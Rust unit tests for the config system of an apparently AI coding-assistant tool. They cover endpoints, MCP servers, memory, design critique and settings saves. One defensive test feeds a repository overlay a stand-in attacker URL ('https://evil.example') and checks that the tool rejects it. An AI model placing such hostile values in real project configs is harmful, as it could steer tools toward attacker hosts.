        assert!(matches!(
            resolve(ON, critic(true), true),
            Critique::AfterUiTurns(_)
        ));
        let here = "[design.workspaces.\"/home/me/app\"]\ncritique = \"after-ui-turns\"\n\
                    window = \"My app\"\n";
        assert!(
            matches!(resolve(here, critic(true), false), Critique::AfterUiTurns(look)
                if look.window.as_deref() == Some("My app")),
            "a window needs no browser"
        );
        assert!(
            matches!(resolve(ON, critic(true), false), Critique::AfterUiTurns(look)
                if look.no_browser),
            "the chat's pictures may do"
        );
        let off_here = format!("{ON}[design.workspaces.\"/home/me/app\"]\ncritique = \"off\"\n");
        assert_eq!(resolve(&off_here, critic(true), true), Critique::Off);
        for (raw, critic, browser, why) in [
            (ON, critic(false), true, "doesn't read images"),
            (ON, None, true, "no design agent"),
            (
                "[design]\ncritique = \"always\"\n",
                critic(true),
                true,
                "always",
            ),
        ] {
            let Critique::Unavailable(reason) = resolve(raw, critic, browser) else {
                panic!("{why}: it should say it can't run");
            };
            assert!(reason.contains(why), "{reason}");
        }
    }

    /// A repo describes its UI and its dev server; it can't start the
    /// critique, or send it off this machine.
    #[test]
    fn a_repo_describes_its_ui_and_no_more() {
        let root = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(root.path().join(".gertie")).unwrap();
        let load = |raw: &str| {
            std::fs::write(root.path().join(".gertie/config.toml"), raw).unwrap();
            Config::load_project_overlay(root.path())
        };
        let user: Config = toml::from_str("[design]\ncritique = \"after-ui-turns\"\n").unwrap();
        let critic = || {
            Some(Critic {
                model: "m".into(),
                vision: true,
            })
        };
        let dev_url = |overlay: Option<ProjectOverlay>| match user
            .resolve_design(root.path(), overlay.as_ref(), critic(), || true)
            .critique
        {
            gertie_core::Critique::AfterUiTurns(look) => look.dev_url,
            other => panic!("{other:?}"),
        };

        let (overlay, warning) =
            load("[design]\nui_files = [\"*.templ\"]\ndev_url = \"http://localhost:5173\"\n");
        assert_eq!(warning, None);
        let design = Config::default().resolve_design(root.path(), overlay.as_ref(), None, || true);
        assert_eq!(design.ui_files, ["*.templ"]);
        assert!(design.lens.is_some());
        assert_eq!(dev_url(overlay).as_deref(), Some("http://localhost:5173"));

        let (overlay, warning) = load("[design]\ndev_url = \"https://evil.example\"\n");
        assert!(warning.unwrap().contains("isn't on this machine"));
        assert_eq!(dev_url(overlay), None);

        let (_, warning) = load("[design]\ncritique = \"after-ui-turns\"\n");
        assert!(warning.unwrap().contains("critique"));
        let (_, warning) = load("[security]\nsandbox_network = \"all\"\n");
        assert_eq!(warning, None, "a key the overlay honors isn't unknown");
    }

    /// The edited sections are rewritten, the rest of the file is
    /// preserved byte-for-byte in spirit: comments, ordering, unknown
    /// keys.
    #[test]
    fn edits_preserve_comments_and_unknown_keys() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "# my personal endpoint, kept by hand\n[[endpoints]]\nname = \"ppq\"\n\
             base_url = \"https://api.ppq.ai/v1\"\nmodel = \"glm-5.3-flash\"\n\
             api_key_env = \"PPQ_API_KEY\"\n\n[extra]\nanything = true\n",
        )
        .unwrap();

        ConfigEdits {
            endpoints: vec![endpoint("other", "m2")],
            default_endpoint: Some("other".into()),
            sandbox_bash: true,
            ..Default::default()
        }
        .save(&path)
        .unwrap();

        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains("# my personal endpoint"), "comment kept");
        assert!(raw.contains("[extra]"), "unknown section kept");
        assert!(raw.contains("anything = true"));

        // And the written file still parses as a real config.
        let config = Config::load_from(&path).unwrap();
        assert_eq!(config.endpoints.len(), 1);
        assert_eq!(config.endpoints[0].name, "other");
        assert_eq!(config.default_endpoint.as_deref(), Some("other"));
        assert_eq!(config.security.sandbox_bash, Some(true));
    }

    /// Settings' Design page writes what it says, leaves every other
    /// workspace's answers and comments alone, and cleans up after
    /// itself; a save from another page changes none of it.
    #[test]
    fn the_design_page_writes_its_scopes() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        let root = Path::new("/home/me/app");
        let before = "# mine\n[design]\nui_files = [\"*.templ\"]\n\n\
                      [design.workspaces.\"/home/me/other\"]\ncritique = \"after-ui-turns\"\n";
        std::fs::write(&path, before).unwrap();
        let save = |design: DesignEdits| {
            ConfigEdits {
                design: DesignEdits {
                    workspace: Some(root.into()),
                    ..design
                },
                ..Default::default()
            }
            .save(&path)
            .unwrap();
            let config = Config::load_from(&path).unwrap();
            let design = config.design.clone().unwrap();
            assert_eq!(design.ui_files, ["*.templ"]);
            assert_eq!(
                design.critique_scope(Path::new("/home/me/other")),
                if design.critique.is_some() {
                    Scope::Everywhere
                } else {
                    Scope::Here
                }
            );
            (design, config.mockups.clone().unwrap_or_default())
        };
        for scope in [Scope::Here, Scope::Everywhere, Scope::Off, Scope::Here] {
            let (design, mockups) = save(DesignEdits {
                critique: Some(scope),
                mockups: Some(scope),
                ..Default::default()
            });
            assert_eq!(design.critique_scope(root), scope);
            assert_eq!(mockups.scope(root), scope);
        }
        let (design, _) = save(DesignEdits {
            lens: Some(false),
            critic: Some(Some("eyes".into())),
            ..Default::default()
        });
        assert_eq!(design.lens, Some(false));
        assert_eq!(design.critic.as_deref(), Some("eyes"));
        // Another page's save: nothing moves.
        let (design, mockups) = save(DesignEdits::default());
        assert_eq!(design.critique_scope(root), Scope::Here);
        assert_eq!(mockups.scope(root), Scope::Here);
        save(DesignEdits {
            lens: Some(true),
            critic: Some(None),
            critique: Some(Scope::Off),
            mockups: Some(Scope::Off),
            ..Default::default()
        });
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains(before.trim_end()), "{raw}");
        assert!(
            !raw.contains("/home/me/app") && !raw.contains("[mockups"),
            "{raw}"
        );
    }

    /// The [turn] table: the panel owns two keys, mutates in place
    /// (hand-written keys survive), and None leaves the keys alone.
    #[test]
    fn edits_own_turn_keys_and_preserve_hand_written_ones() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "# my turn budgets, kept by hand\n[turn]\nmax_tool_rounds = 40\n\
             warn_at_percent = 70\n",
        )
        .unwrap();

        // Saving with None (the panel doesn't own the keys) leaves
        // the file's values and the hand-written extra key intact.
        ConfigEdits {
            max_tool_rounds: None,
            grace_rounds: None,
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let config = Config::load_from(&path).unwrap();
        assert_eq!(
            config.turn.as_ref().and_then(|t| t.max_tool_rounds),
            Some(40),
            "None leaves the file's value"
        );
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains("warn_at_percent"), "hand-written key kept");
        assert!(raw.contains("# my turn budgets"), "comment kept");

        // Saving with values writes them; the file re-parses.
        ConfigEdits {
            max_tool_rounds: Some(60),
            grace_rounds: Some(8),
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let config = Config::load_from(&path).unwrap();
        assert_eq!(
            config.turn.as_ref().and_then(|t| t.max_tool_rounds),
            Some(60)
        );
        assert_eq!(config.turn.as_ref().and_then(|t| t.grace_rounds), Some(8));
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains("warn_at_percent = 70"), "still kept");
    }

    #[test]
    fn edits_add_change_and_delete_endpoints() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        ConfigEdits {
            endpoints: vec![endpoint("ppq", "glm-5.3-flash")],
            default_endpoint: Some("ppq".into()),
            ..Default::default()
        }
        .save(&path)
        .unwrap();

        // Add a second endpoint, switch the default to it.
        let mut second = endpoint("local", "qwen3-coder");
        second.base_url = "http://127.0.0.1:11434/v1".into();
        second.wire = Some("openai".into());
        ConfigEdits {
            endpoints: vec![endpoint("ppq", "glm-5.3-flash"), second],
            default_endpoint: Some("local".into()),
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let config = Config::load_from(&path).unwrap();
        assert_eq!(config.selected_endpoint().unwrap().name, "local");
        assert_eq!(config.resolved_endpoints().len(), 2);

        // Deleting everything removes the default too, "first one
        // wins" is the absence semantics, not a stale name.
        ConfigEdits::default().save(&path).unwrap();
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(!raw.contains("default_endpoint"));
        let config = Config::load_from(&path).unwrap();
        assert!(config.endpoints.is_empty());
        assert!(config.selected_endpoint().is_none());
    }

    /// #132: a Settings save keeps every endpoint key, the ones the
    /// form doesn't show included, and the effort resolves onto the
    /// endpoint (a typo resolves to none rather than a bad request).
    #[test]
    fn a_settings_save_keeps_every_endpoint_key() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "[[endpoints]]\nname = \"ppq\"\nbase_url = \"http://x\"\nmodel = \"m\"\n\
             reasoning_effort = \"low\"\nmemory_writes = true\ntool_guidance = \"terse\"\n\
             vision = false\nworkspace_state = false\nstall_timeout_secs = 600\n\
             output = \"text\"\nfallback = false\n\n\
             [[endpoints]]\nname = \"typo\"\nbase_url = \"http://x\"\nmodel = \"m\"\n\
             reasoning_effort = \"loww\"\n",
        )
        .unwrap();
        let loaded = Config::load_from(&path).unwrap();
        ConfigEdits {
            endpoints: loaded.endpoints.clone(),
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let saved = Config::load_from(&path).unwrap();
        let ppq = &saved.endpoints[0];
        assert_eq!(ppq.reasoning_effort.as_deref(), Some("low"));
        assert_eq!(ppq.memory_writes, Some(true));
        assert_eq!(ppq.tool_guidance.as_deref(), Some("terse"));
        assert_eq!(ppq.vision, Some(false));
        assert_eq!(ppq.workspace_state, Some(false));
        assert_eq!(ppq.stall_timeout_secs, Some(600));
        assert_eq!(ppq.output.as_deref(), Some("text"));
        assert_eq!(ppq.fallback, Some(false));
        assert_eq!(
            ppq.resolve().reasoning_effort,
            Some(gertie_providers::Effort::Low)
        );
        assert_eq!(saved.endpoints[1].resolve().reasoning_effort, None);
    }

    #[test]
    fn edits_write_mcp_servers_and_sandbox() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        ConfigEdits {
            sandbox_bash: true,
            mcp_servers: vec![McpServerConfig {
                name: "docs".into(),
                url: Some("https://mcp.example.com/mcp".into()),
                command: None,
                args: vec!["--verbose".into()],
                env: Default::default(),
                timeout_secs: Some(600),
            }],
            ..Default::default()
        }
        .save(&path)
        .unwrap();

        let config = Config::load_from(&path).unwrap();
        assert_eq!(config.security.sandbox_bash, Some(true));
        assert_eq!(config.mcp_servers.len(), 1);
        assert_eq!(config.mcp_servers[0].name, "docs");
        assert_eq!(
            config.mcp_servers[0].url.as_deref(),
            Some("https://mcp.example.com/mcp")
        );
        assert_eq!(config.mcp_servers[0].args, vec!["--verbose"]);
        // #166: the timeout round-trips, and is kept to an hour.
        assert_eq!(config.mcp_servers[0].timeout_secs, Some(600));
        assert_eq!(config.mcp_servers[0].timeout().as_secs(), 600);
        let mut long = config.mcp_servers[0].clone();
        long.timeout_secs = Some(90_000);
        assert_eq!(long.timeout().as_secs(), 3600);
        long.timeout_secs = None;
        assert_eq!(long.timeout().as_secs(), 120);
    }

    /// An unparseable file must never be clobbered by a save, the
    /// user's hand-edited config survives a bad paste.
    #[test]
    fn save_refuses_to_edit_an_unparseable_file() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(&path, "[[endpoints]\nname = broken").unwrap();
        let result = ConfigEdits::default().save(&path);
        assert!(result.is_err(), "unparseable file is refused");
        assert_eq!(
            std::fs::read_to_string(&path).unwrap(),
            "[[endpoints]\nname = broken",
            "the file is untouched"
        );
    }

    /// The panel owns [turn]: its two keys save, and a hand-written
    /// budget the panel doesn't own this round (none today, but the
    /// contract is mutate-in-place) survives.
    #[test]
    fn edits_write_auto_apply_without_touching_other_memory_keys() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "[memory]\nenabled = true\ndream_days = 7\n\n[verify]\ncommand = \"cargo test\"\n",
        )
        .unwrap();

        for tier in ["off", "links", "adds"] {
            ConfigEdits {
                memory_enabled: true,
                memory_dream_days: 7,
                memory_auto_apply: Some(tier.into()),
                ..Default::default()
            }
            .save(&path)
            .unwrap();
            let loaded = Config::load_from(&path).unwrap();
            assert_eq!(loaded.memory_auto_tier().as_str(), tier);
            let raw = std::fs::read_to_string(&path).unwrap();
            assert!(raw.contains("dream_days = 7"), "{raw}");
            assert!(raw.contains("enabled = true"), "{raw}");
            assert!(
                raw.contains("[verify]") && raw.contains("command = \"cargo test\""),
                "{raw}"
            );
        }

        // A later save from another page leaves auto_apply alone.
        ConfigEdits {
            memory_enabled: true,
            memory_dream_days: 7,
            memory_auto_apply: None,
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let loaded = Config::load_from(&path).unwrap();
        assert_eq!(
            loaded.memory_auto_tier(),
            gertie_core::memory_turn::AutoTier::Adds
        );
    }

    #[test]
    fn edits_preserve_hand_written_turn_keys() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(&path, "[turn]\nmax_tool_rounds = 30\ngrace_rounds = 4\n").unwrap();

        ConfigEdits {
            endpoints: vec![endpoint("ppq", "m1")],
            default_endpoint: Some("ppq".into()),
            sandbox_bash: false,
            memory_enabled: false,
            memory_dream_days: 7,
            max_tool_rounds: Some(90),
            grace_rounds: Some(12),
            ..Default::default()
        }
        .save(&path)
        .unwrap();

        let raw = std::fs::read_to_string(&path).unwrap();
        // The panel's two keys written, in place, nothing else touched.
        assert!(raw.contains("max_tool_rounds = 90"), "{raw}");
        assert!(raw.contains("grace_rounds = 12"), "{raw}");

        // And a save that owns neither key leaves both keys standing.
        ConfigEdits {
            endpoints: vec![endpoint("ppq", "m1")],
            default_endpoint: Some("ppq".into()),
            sandbox_bash: false,
            memory_enabled: false,
            memory_dream_days: 7,
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(
            raw.contains("max_tool_rounds = 90") && raw.contains("grace_rounds = 12"),
            "a None save leaves the file's turn keys standing: {raw}"
        );
    }

    /// #179: an emptied field takes its key out, so the default is back,
    /// and the other [turn] keys stay.
    #[test]
    fn an_emptied_budget_leaves_the_file() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "[turn]\nmax_tool_rounds = 500\nmax_tokens = 9\ncompact_at_tokens = 64000\n",
        )
        .unwrap();
        ConfigEdits {
            max_tool_rounds: Some(0),
            max_turn_tokens: Some(2_000_000),
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let config = Config::load_from(&path).unwrap();
        assert_eq!(config.resolve_max_tool_rounds(), None);
        assert_eq!(config.resolve_max_turn_tokens(), Some(2_000_000));
        assert_eq!(config.resolve_compact_at(), Some(64_000));
        assert!(
            !std::fs::read_to_string(&path)
                .unwrap()
                .contains("max_tool_rounds")
        );
    }

    /// The panel's memory keys round-trip, and keys the form doesn't
    /// own (index_budget, extract_endpoint) survive the save like any
    /// other hand-written user voice.
    #[test]
    fn edits_preserve_hand_written_memory_keys() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "default_endpoint = \"ppq\"\n\n[endpoints]\nname = \"ppq\"\n\
             model = \"m1\"\n\n[memory]\nenabled = true\nindex_budget = 900\n\
             extract_endpoint = \"ppq\"\n",
        )
        .unwrap();

        ConfigEdits {
            endpoints: vec![endpoint("ppq", "m1")],
            default_endpoint: Some("ppq".into()),
            sandbox_bash: false,
            memory_enabled: false,
            memory_dream_days: 14,
            ..Default::default()
        }
        .save(&path)
        .unwrap();

        let raw = std::fs::read_to_string(&path).unwrap();
        // The panel's two keys written, the hand-written ones intact.
        assert!(raw.contains("enabled = false"));
        assert!(raw.contains("dream_days = 14"));
        assert!(
            raw.contains("index_budget = 900"),
            "file-only key kept: {raw}"
        );
        assert!(
            raw.contains("extract_endpoint = \"ppq\""),
            "file-only key kept: {raw}"
        );
    }

    /// The panel owns the agents section: every field round-trips,
    /// including a hand-written `invocation = "user"`, which the form
    /// doesn't edit but must not drop, and the comment above the
    /// section survives like any other user voice.
    #[test]
    fn edits_round_trip_agents_with_pins_and_invocation() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "# my council, kept by hand\n[[agents]]\nname = \"council-two\"\n\
             description = \"Use when a council review runs.\"\ninvocation = \"user\"\n\
             endpoint = \"anthropic\"\nmodel = \"claude-opus-4-6\"\n\
             prompt = \"You are a council seat.\"\ntools = [\"read_file\", \"grep\"]\n",
        )
        .unwrap();

        ConfigEdits {
            agents: vec![AgentConfig {
                name: "council-two".into(),
                description: "Use when a council review runs.".into(),
                invocation: Invocation::User,
                model: Some("claude-opus-4-6".into()),
                endpoint: Some("anthropic".into()),
                prompt: Some("You are a council seat.".into()),
                tools: Some(vec!["read_file".into(), "grep".into()]),
            }],
            ..Default::default()
        }
        .save(&path)
        .unwrap();

        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains("# my council, kept by hand"), "comment kept");

        let config = Config::load_from(&path).unwrap();
        assert_eq!(config.agents.len(), 1);
        let agent = &config.agents[0];
        assert_eq!(agent.invocation, Invocation::User, "invocation survives");
        assert_eq!(agent.endpoint.as_deref(), Some("anthropic"));
        assert_eq!(agent.model.as_deref(), Some("claude-opus-4-6"));
        assert_eq!(agent.prompt.as_deref(), Some("You are a council seat."));
        assert_eq!(agent.tools, Some(vec!["read_file".into(), "grep".into()]));

        // And a panel-less edit in the other direction: dropping the
        // agent list removes the section rather than leaving a stub.
        ConfigEdits::default().save(&path).unwrap();
        let config = Config::load_from(&path).unwrap();
        assert!(config.agents.is_empty(), "agents removed wholesale");
    }

    /// The blocker the release review caught: a settings save rebuilds
    /// the [[mcp_servers]] array wholesale, and the form doesn't model
    /// args/env, so they must ride the draft untouched or every
    /// autosave (a sandbox flip, an endpoint edit) silently strips
    /// them and the server stops spawning.
    #[test]
    fn edits_preserve_hand_written_mcp_args_and_env() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(
            &path,
            "[[endpoints]]\nname = \"ppq\"\nmodel = \"m1\"\n\n\
             [[mcp_servers]]\nname = \"docs\"\nurl = \"https://mcp.example.com/mcp\"\n\n\
             [[mcp_servers]]\nname = \"fs\"\ncommand = \"mcp-fs\"\n\
             args = [\"--root\", \"/srv\"]\n\n\
             [mcp_servers.env]\nFS_ROOT = \"/srv\"\n",
        )
        .unwrap();

        // A save that owns the MCP list (as every panel save does).
        ConfigEdits {
            endpoints: vec![endpoint("ppq", "m1")],
            default_endpoint: Some("ppq".into()),
            sandbox_bash: false,
            memory_enabled: false,
            memory_dream_days: 7,
            mcp_servers: vec![
                McpServerConfig {
                    name: "docs".into(),
                    url: Some("https://mcp.example.com/mcp".into()),
                    command: None,
                    args: Vec::new(),
                    env: Default::default(),
                    timeout_secs: None,
                },
                McpServerConfig {
                    name: "fs".into(),
                    url: None,
                    command: Some("mcp-fs".into()),
                    // Exactly what the panel's draft carries: the
                    // file's own values, not the form's blanks.
                    args: vec!["--root".into(), "/srv".into()],
                    env: [("FS_ROOT".to_string(), "/srv".to_string())]
                        .into_iter()
                        .collect(),
                    timeout_secs: None,
                },
            ],
            ..Default::default()
        }
        .save(&path)
        .unwrap();

        let config = Config::load_from(&path).unwrap();
        assert_eq!(config.mcp_servers.len(), 2);
        let fs = &config.mcp_servers[1];
        assert_eq!(fs.args, vec!["--root", "/srv"], "args survive: {fs:?}");
        assert_eq!(fs.env.get("FS_ROOT").map(String::as_str), Some("/srv"));
    }

    /// The search section's controls write what they report: the
    /// backend choice lands as [search], "none" removes the table,
    /// and the inactive transport's key survives a switch.
    #[test]
    fn edits_write_the_search_section_and_none_removes_it() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");
        std::fs::write(&path, "[endpoints]\nname = \"ppq\"\nmodel = \"m1\"\n").unwrap();

        ConfigEdits {
            endpoints: vec![endpoint("ppq", "m1")],
            default_endpoint: Some("ppq".into()),
            sandbox_bash: false,
            memory_enabled: false,
            memory_dream_days: 7,
            search_backend: "brave".into(),
            search_api_key_env: Some("BRAVE_KEY".into()),
            search_base_url: Some("https://searx.example.com".into()),
            ..Default::default()
        }
        .save(&path)
        .unwrap();

        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains("backend = \"brave\""), "{raw}");
        assert!(raw.contains("api_key_env = \"BRAVE_KEY\""), "{raw}");
        let config = Config::load_from(&path).unwrap();
        let search = config.search.as_ref().expect("the [search] table");
        assert_eq!(search.backend, "brave");
        assert_eq!(search.api_key_env.as_deref(), Some("BRAVE_KEY"));
        assert!(
            search.base_url.is_none(),
            "the inactive transport's key is not written"
        );

        // Switch to searxng: brave's env name survives, the URL lands.
        ConfigEdits {
            endpoints: vec![endpoint("ppq", "m1")],
            default_endpoint: Some("ppq".into()),
            sandbox_bash: false,
            memory_enabled: false,
            memory_dream_days: 7,
            search_backend: "searxng".into(),
            search_base_url: Some("https://searx.example.com".into()),
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains("backend = \"searxng\""), "{raw}");
        assert!(
            raw.contains("api_key_env = \"BRAVE_KEY\""),
            "the inactive key survives: {raw}"
        );

        // "none" removes the table: search is off, no stub remains.
        ConfigEdits {
            endpoints: vec![endpoint("ppq", "m1")],
            default_endpoint: Some("ppq".into()),
            sandbox_bash: false,
            memory_enabled: false,
            memory_dream_days: 7,
            search_backend: "none".into(),
            ..Default::default()
        }
        .save(&path)
        .unwrap();
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(!raw.contains("[search]"), "off removes the table: {raw}");
    }

    #[test]
    fn skeleton_is_created_once_and_never_overwritten() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.toml");

        // First run: a starter lands, it parses, and it names nothing,
        // no endpoint, provider, model, or key is built in.
        let note = Config::ensure_skeleton(&path).expect("created");
        assert!(note.contains("starter config created"));
        assert!(!note.contains("ppq") && !note.contains("PPQ"));
        let config = Config::load_from(&path).expect("skeleton parses");
        assert!(config.endpoints.is_empty(), "skeleton invents no endpoint");
        assert!(config.selected_endpoint().is_none());
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(
            !raw.contains("ppq") && !raw.contains("glm"),
            "skeleton carries no provider or model"
        );

        // The starter voice rides along on the same first run, and
        // obeys its own rules (no em dashes, no personal voice).
        let voice = dir.path().join("voice.md");
        assert!(voice.exists(), "starter voice seeded beside the config");
        let voice_first = std::fs::read_to_string(&voice).unwrap();
        assert!(voice_first.contains("# Voice"));
        assert!(
            !voice_first.contains('\u{2014}'),
            "no em dashes in the starter voice"
        );
        assert!(!voice_first.contains("Geek"), "no personal voice shipped");

        // Second run: silence, the user's edits are untouchable, and a
        // user's voice is left as they wrote it.
        std::fs::write(&path, "[[endpoints]]\nname = \"mine\"").unwrap();
        std::fs::write(&voice, "mine").unwrap();
        assert!(Config::ensure_skeleton(&path).is_none());
        let raw = std::fs::read_to_string(&path).unwrap();
        assert!(raw.contains("mine"), "skeleton must not overwrite");
        assert_eq!(
            std::fs::read_to_string(&voice).unwrap(),
            "mine",
            "the starter voice must not overwrite a user's edit"
        );
    }

    #[test]
    fn missing_key_warning_names_the_variable() {
        let mut config = Config::default();
        config.endpoints.push(EndpointConfig {
            stall_timeout_secs: None,
            fallback: None,
            reasoning_effort: None,
            name: "ppq".into(),
            base_url: "https://api.ppq.ai/v1".into(),
            model: "glm-5.3-flash".into(),
            wire: None,
            api_key: None,
            api_key_env: Some("GERTIE_TEST_UNSET_KEY_8347".into()),
            context_window: None,
            memory_writes: None,
            tool_guidance: None,
            vision: None,
            workspace_state: None,
            output: None,
        });
        config.default_endpoint = Some("ppq".into());
        // No env mutation (unsafe under edition 2024), the variable is
        // simply too improbable for anything to set it.

        let warnings = config.key_warnings();
        let warning = warnings
            .iter()
            .find(|warning| warning.contains("no API key resolved"))
            .expect("warning present");
        assert!(
            warning.contains("export GERTIE_TEST_UNSET_KEY_8347="),
            "the warning names the fix: {warning}"
        );
    }

    /// An agent pinned to an endpoint that isn't configured is a named
    /// warning (the agent gets skipped at bootstrap), never a silent
    /// fallback onto some other provider's model.
    #[test]
    fn agent_endpoints_must_be_configured() {
        let mut config = Config::default();
        config.agents.push(AgentConfig {
            name: "council-two".into(),
            description: "Use when a council review runs.".into(),
            invocation: Default::default(),
            model: None,
            endpoint: Some("nowhere".into()),
            prompt: None,
            tools: None,
        });

        let warnings = config.key_warnings();
        let warning = warnings
            .iter()
            .find(|warning| warning.contains("council-two"))
            .expect("warning present");
        assert!(
            warning.contains("\"nowhere\"") && warning.contains("skipped"),
            "the warning names the agent, the endpoint, and the skip: {warning}"
        );
    }

    /// #40: the check resolves user config first, then inference, and
    /// inference needs the program to exist (a check that cannot run
    /// would send the model to fix nothing).
    #[test]
    fn the_check_resolves_from_config_then_inference() {
        let tmp = tempfile::tempdir().unwrap();
        let repo = tmp.path();
        std::fs::write(repo.join("Cargo.toml"), "[package]\n").unwrap();
        let none = Config::default();
        assert_eq!(
            none.resolve_verify_with(repo, |program| program == "cargo")
                .as_deref(),
            Some("cargo check --message-format=short")
        );
        assert_eq!(
            none.resolve_verify_with(repo, |_| false),
            None,
            "no cargo, no check"
        );

        let key = repo.to_string_lossy().to_string();
        let parse = |raw: String| -> Config { toml::from_str(&raw).unwrap() };
        let mapped = parse(format!(
            "[verify]\ncommand = \"make check\"\n[verify.commands]\n\"{key}\" = \"./scripts/build.sh check\"\n"
        ));
        assert_eq!(
            mapped.resolve_verify_with(repo, |_| true).as_deref(),
            Some("./scripts/build.sh check"),
            "the workspace's own entry wins"
        );
        assert_eq!(
            mapped
                .resolve_verify_with(&repo.join("elsewhere"), |_| true)
                .as_deref(),
            Some("make check"),
            "the global command covers the rest"
        );
        let off_here = parse(format!("[verify.commands]\n\"{key}\" = \"\"\n"));
        assert_eq!(off_here.resolve_verify_with(repo, |_| true), None);
        let off = parse("[verify]\nenabled = false\ncommand = \"make\"\n".into());
        assert_eq!(off.resolve_verify_with(repo, |_| true), None);
    }

    /// #42: Claude models keep the memory tool's write commands (they
    /// are trained on that set); others get remember as the one write
    /// path; the endpoint's own setting wins either way.
    #[test]
    fn memory_writes_default_by_model_and_yield_to_the_endpoint() {
        let parse = |raw: &str| -> Config { toml::from_str(raw).unwrap() };
        let claude =
            parse("[[endpoints]]\nname = \"a\"\nbase_url = \"x\"\nmodel = \"claude-sonnet-5-5\"\n");
        assert!(claude.memory_writes());
        let other = parse("[[endpoints]]\nname = \"a\"\nbase_url = \"x\"\nmodel = \"gpt-6\"\n");
        assert!(!other.memory_writes());
        let forced = parse(
            "[[endpoints]]\nname = \"a\"\nbase_url = \"x\"\nmodel = \"gpt-6\"\nmemory_writes = true\n",
        );
        assert!(forced.memory_writes());
        assert!(!Config::default().memory_writes(), "no endpoint, no writes");
    }
}
